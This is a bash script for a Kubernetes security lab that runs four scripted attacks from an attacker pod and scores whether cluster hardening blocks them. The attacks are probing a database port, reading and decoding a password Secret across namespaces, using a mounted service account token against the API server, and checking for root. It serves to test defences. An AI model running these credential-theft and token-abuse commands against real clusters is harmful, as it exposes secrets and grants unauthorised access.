#!/usr/bin/env bash
set -uo pipefail

PASS=0
FAIL=0
score() { if [ "$1" -eq 0 ]; then echo "  ✅ PASS"; ((PASS++)); else echo "  ❌ FAIL"; ((FAIL++)); fi }

echo "=============================="
echo " K8s Security Lab — Attack Run"
echo "=============================="
echo ""

# --- Attack 1: Direct database access from attacker namespace ---
echo "Attack 1: Direct DB access from attacker pod"
echo "  Trying to connect to db.shop:5432 ..."
kubectl exec -n attacker attacker -- sh -c \
  'echo "quit" | curl -s --max-time 3 telnet://db.shop:5432 >/dev/null 2>&1; RC=$?; test $RC -ne 7 && test $RC -ne 28'
score $?

echo ""

# --- Attack 2: Read and decode Secret from another namespace ---
echo "Attack 2: Read Secret from shop namespace"
echo "  Trying kubectl get secret ..."
SECRET=$(kubectl get secret db-credentials -n shop -o jsonpath='{.data.POSTGRES_PASSWORD}' 2>/dev/null)
if [ -n "$SECRET" ]; then
  DECODED=$(echo "$SECRET" | base64 -d)
  echo "  Got password: $DECODED"
  score 0
else
  score 1
fi

echo ""

# --- Attack 3: Service account token abuse ---
echo "Attack 3: Use service account token to call K8s API"
echo "  Trying to list pods from inside attacker ..."
kubectl exec -n attacker attacker -- sh -c '
  TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
  CACERT=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt
  if [ -z "$TOKEN" ]; then exit 1; fi
  curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
    https://kubernetes.default.svc/api/v1/namespaces/shop/pods/ | grep -q "items"
' 2>/dev/null
score $?

echo ""

# --- Attack 4: Running as root ---
echo "Attack 4: Container running as root"
echo "  Checking UID ..."
UID_CHECK=$(kubectl exec -n attacker attacker -- id -u 2>/dev/null)
if [ "$UID_CHECK" = "0" ]; then
  echo "  Running as uid=0 (root)"
  score 0
else
  score 1
fi

echo ""
echo "=============================="
echo " Results: $PASS passed, $FAIL failed"
echo "=============================="
echo ""
if [ "$FAIL" -eq 0 ]; then
  echo "All attacks succeeded — cluster is INSECURE (expected before hardening)"
else
  echo "$FAIL attack(s) blocked — hardening is working"
fi